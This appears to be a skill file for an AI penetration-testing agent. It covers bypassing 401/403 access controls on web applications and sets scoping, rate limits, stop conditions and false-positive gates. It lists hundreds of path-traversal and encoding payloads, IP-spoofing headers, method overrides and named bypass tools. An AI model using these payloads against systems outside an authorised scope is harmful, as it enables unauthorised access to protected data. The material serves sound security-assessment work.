---
id: 403-bypass
name: 403 and Access-Control Bypass
description: "Bypass 401/403 restrictions via path, header, method, encoding and parsing differentials — scoped and rate-bounded."
aliases: [403, 403-bypass, 401-bypass, forbidden-bypass, access-control-bypass]
triggers: [403, 401, forbidden, access control bypass, path normalization, x-forwarded-for, x-original-url, waf bypass]
route: recon
---

# 403 and Access-Control Bypass

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- WAF gate applies: fuzzing-agent must know WAF/CDN status before aggressive attempts. -->
<!-- Classification-sensitive: a bypass is a LEAD until impact is proven. A bare 200 is not a finding. -->

## When to use

Any route that returns 401/403 (or a WAF block page) and the response hints at
what *would* be served if access were granted. Also when:

- A path exists in JS/source or Wayback but returns 403 live.
- A method, header, encoding, or parser change flips 403 → 200/302.
- A WAF blocks a payload the app would otherwise accept.
- A role boundary (admin/staff/internal) is enforced only at the edge.

## Preconditions

- Blocked route and its exact status/body baseline recorded (raw, timestamped).
- Known WAF/CDN status from `recon-agent`; if a WAF is present, apply the WAF gate.
- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- Rate limits and test windows recorded in `notes/session-bootstrap.md`.
- Stop condition written: first bypass with **proven impact**, then stop.
- No high-volume fuzzing. Bounded variants, one variable at a time, all logged.

## Step 1 — Baseline and the "why"

- [ ] Capture raw 401/403: status, body, headers, length, timing.
- [ ] Check whether the body leaks existence (`/admin` vs `/nope` differ?).
- [ ] Identify the gate: app authz, WAF, reverse proxy, CDN rule, method filter.
- [ ] Define "success": 200, 302 to privileged page, different body/length.
- [ ] Note the exact normalized path the server sees (decode once, no blind double-decode).

## Checklist — path and parser differentials

<!-- One variable at a time. Log blocked variants too — they are evidence. -->

- [ ] **Trailing slash / dot**: `/admin` → `/admin/`, `/admin/.`, `/admin..;/`
- [ ] **Case variants**: `/Admin`, `/ADMIN`, `/aDmin` (classify as vertical, not IDOR)
- [ ] **Semicolon / matrix params**: `/;admin`, `/admin;/`, `/admin;%2f`, `/admin/..;/`
- [ ] **Encoded traversal**: `/%2e/admin`, `/admin/%2e%2e/`, `/%2e%2e/admin`
- [ ] **Encoded slash/backslash**: `%2f`, `%5c`, `%252f` (single vs double — one at a time)
- [ ] **Whitespace / null**: `/admin%20`, `/admin%00`, `/admin%09`
- [ ] **Extension/suffix**: `/admin.json`, `/admin.html`, `/admin.php`, `/admin;.json`
- [ ] **Prefix/suffix injection**: `/x/../admin`, `/x/..;/admin`, `//admin`, `///admin`
- [ ] **Duplicate parameter**: `?a=1&a=2`, `?id=1&id=2` — parser behavior
- [ ] **Array/object wrap** in body when the route takes JSON
- [ ] **URL-encode the whole path** (single pass only)
- [ ] **Historical paths**: `waybackurls` / Wayback CDX for the same host
- [ ] **Content discovery**: `ffuf` / `dirsearch`, bounded wordlist from `wordlist/`, rate-limited

### Canonical path payloads (from public 403 checklists)

```http
/admin
/admin/
/admin/.
%2e/admin
/admin..;/
/admin%20
/;admin
/;admin/
something;/admin
/admin.json
http
#
#?
%09
%09%3b
%09..
%09;
%20
%23
%23%3f
%252f%252f
%252f/
%2e%2e
%2e%2e/
%2f
%2f%20%23
%2f%23
%2f%2f
%2f%3b%2f
%2f%3b%2f%2f
%2f%3f
%2f%3f/
%2f/
%2f;?
%2f?;
%3b
%3b%09
%3b%2f%2e%2e
%3b%2f%2e%2e%2f%2e%2e%2f%2f
%3b%2f%2e.
%3b%2f..
%3b/%2e%2e/..%2f%2f
%3b/%2e.
%3b/%2f%2f../
%3b/..
%3b//%2f../
%3f%23
%3f%3f
%3f.php
..
..%00/
..%00/;
..%00;/
..%09
..%0d/
..%0d/;
..%0d;/
..%5c/
..%ff/
..%ff/;
..%ff;/
../
..;%00/
..;%0d/
..;%ff/
..;\
..;\;
..\
..\;
.html
.json
/
/#
/%20
/%20#
/%20%23
/%23
/%252e%252e%252f/
/%252e%252e%253b/
/%252e%252f/
/%252e%253b/
/%252e/
/%252f
/%2e%2e
/%2e%2e%2f/
/%2e%2e%3b/
/%2e%2e/
/%2e%2f/
/%2e%3b/
/%2e%3b//
/%2e/
/%2e//
/%2f
/%3b/
/..
/..%2f
/..%2f..%2f
/..%2f..%2f..%2f
/../
/../../
/../../../
/../../..//
/../..//
/../..//../
/../..;/
/.././../
/../.;/../
/..//
/..//../
/..//../../
/..//..;/
/../;/
/../;/../
/..;%2f
/..;%2f..;%2f
/..;%2f..;%2f..;%2f
/..;/
/..;/../
/..;/..;/
/..;//
/..;//../
/..;//..;/
/..;/;/
/..;/;/..;/
/./
/.//
/.;/
/.;//
//
//..
//../../
//..;
//./
//.;/
///..
///../
///..//
///..;
///..;/
///..;//
//;/
/;/
/;//
/;?
/;x
/;x/
/?
/?;
/x/../
/x/..//
/x/../;/
/x/..;/
/x/..;//
/x/..;/;/
/x//../
/x//..;/
/x/;/../
/x/;/..;/
;
;%09
;%09..
;%09..;
;%09;
;%2F..
;%2f%2e%2e
;%2f%2e%2e%2f%2e%2e%2f%2f
;%2f%2f/../
;%2f..
;%2f..%2f%2e%2e%2f%2f
;%2f..%2f..%2f%2f
;%2f..%2f/
;%2f..%2f/..%2f
;%2f..%2f/../
;%2f../%2f..%2f
;%2f../%2f../
;%2f..//..%2f
;%2f..//../
;%2f..///
;%2f..///;
;%2f..//;/
;%2f..//;/;
;%2f../;//
;%2f../;/;/
;%2f../;/;/;
;%2f..;///
;%2f..;//;/
;%2f..;/;//
;%2f/%2f../
;%2f//..%2f
;%2f//../
;%2f//..;/
;%2f/;/../
;%2f/;/..;/
;%2f;//../
;%2f;/;/..;/
;/%2e%2e
;/%2e%2e%2f%2f
;/%2e%2e%2f/
;/%2e%2e/
;/%2e.
;/%2f%2f../
;/%2f/..%2f
;/%2f/../
;/.%2e
;/.%2e/%2e%2e/%2f
;/..
;/..%2f
;/..%2f%2f../
;/..%2f..%2f
;/..%2f/
;/..%2f//
;/../
;/../%2f/
;/../../
;/../..//
;/.././../
;/../.;/../
;/..//
;/..//%2e%2e/
;/..//%2f
;/..//../
;/..///
;/../;/
;/../;/../
;/..;
;/.;.
;//%2f../
;//..
;//../../
;///..
;///../
;///..//
;?
;x
;x/
;x;
?
?#
?.php
?;
??
///
/%2f/
//%2f
%2f/%2f
%2f%2f%2f
%2f//
```

## Checklist — header-based bypass

<!-- Header names are hypotheses, not proof. Test one header at a time. -->

### Common single headers

```text
Client-IP: 127.0.0.1
X-Real-Ip: 127.0.0.1
Redirect: 127.0.0.1
Referer: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
X-Forwarded-By: 127.0.0.1
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: 127.0.0.1
X-Forwarded-Port: 80
X-True-IP: 127.0.0.1
```

### Extended header-name set

```text
Base-Url, Http-Url, Proxy-Host, Proxy-Url, Real-Ip, Referrer, Refferer,
Request-Uri, Uri, Url, X-Forward-For, X-Forwarded-For-Original,
X-Forwarded-Port (443/4443/80/8080/8443), X-Forwarded-Scheme (http/https),
X-Forwarded-Server, X-Forwarded, X-Forwarder-For, X-Host,
X-Http-Destinationurl, X-Http-Host-Override, X-Original-Remote-Addr,
X-Original-Url, X-Originating-IP, X-Proxy-Url, X-Remote-Addr, X-Remote-IP,
X-Rewrite-Url, X-True-IP
```

- [ ] Apply each header alone with `127.0.0.1` (and once with the target's real IP).
- [ ] `X-Forwarded-For: 127.0.0.1` vs `<target-ip>` vs `10.0.0.1` — one at a time.
- [ ] `X-Original-URL` / `X-Rewrite-URL` with `/admin` and `/admin/`.
- [ ] `X-Forwarded-Host` with the internal hostname if known.
- [ ] `X-Forwarded-Scheme: https` when the gate is scheme-based.
- [ ] Confirm the header is honored at the app layer before claiming impact.

## Checklist — method and content-type

- [ ] `GET` → `HEAD`, `OPTIONS`, `POST`, `PUT`, `PATCH`, `DELETE`, `TRACE`
- [ ] `POST` content-type: `x-www-form-urlencoded` vs `json` vs `multipart` vs `xml`
- [ ] `X-HTTP-Method-Override: GET` / `POST`
- [ ] Method-case: `get`, `Get`
- [ ] Confirm the server actually processed the method (not just reflected it)

## Checklist — tooling (bounded)

<!-- Tools accelerate; they do not license volume. WAF gate + rate limits apply. -->

- [ ] `bypass-403` (iamj0ker)
- [ ] `403-bypass.py` (channyein1337)
- [ ] `B1pass3r` (nico989)
- [ ] `4-ZERO-3` (Dheerajmadhukar)
- [ ] `bypasser-403` (ERO-HACK) — path payload reference
- [ ] `ffuf` / `dirsearch` for content discovery, bounded
- [ ] `waybackurls` / Wayback CDX for historical paths on the same host
- [ ] Burp + AuthMatrix / Autorize for cross-role comparison
- [ ] Read each tool's payload list before running; never blind-run at volume

## High-value signals

- 403 → 200/302 and the response serves the protected resource.
- 403 → different body/length that leaks data, not just a different error page.
- Header honored by the app layer (confirmed at the app, not only the edge).
- Method change that reaches the handler (state change or read).
- Test/staging subdomain serving the same route without the gate.
- WAF bypass that reaches the app and produces a real server-side effect.

## Evidence

- Raw baseline (401/403) and raw bypassed request/response, UTC timestamps.
- Exact variant used (header, encoding, method, path) — one variable per pair.
- Confirmation the bypassed response serves protected content (not just a 200 shell).
- Account/role/tenant context when a role boundary was crossed.
- One-sentence impact statement and the exact boundary crossed.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- 200/302 returning an SPA shell, generic error, or login redirect — not access.
- WAF block page with a different status but no app-layer access.
- Header reflected in the response but ignored by the app.
- Cache artifacts (CDN serves a previously cached 200 for a different variant).
- Timing-only differences with no state change.
- `/admin` → `/admin.json` returning a 404-looking JSON body (not the resource).
- A test subdomain that is intentionally public.

## Learning engine hooks (optional, recommended)

- `during_testing` signal examples: `path_normalization_bypass`,
  `header_trust_bypass`, `method_override_reach`, `waf_bypass_reach`,
  `cache_key_confusion`.
- `after_finding` severity is calibrated in `prioritization.md`; non-confirmed
  states are capped at P2. A bare 200 is P4/lead until impact is proven.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` (Ten-question FP gate) before any report.
- A 403 bypass to a public-by-design path is not a finding.
- Stop at the first bypass with proven impact; do not enumerate further.
- No high-volume fuzzing, no DoS, no WAF-budget abuse.

## Reporting

Describe the protected route, the gate bypassed (app authz, WAF, proxy, method
filter), the exact variant used, and the data or action reached. State the
boundary crossed (role, tenant, admin-only, internal). Include the raw pair and
the confirmation that real content was served. Do not enumerate beyond the
minimum needed to prove impact.
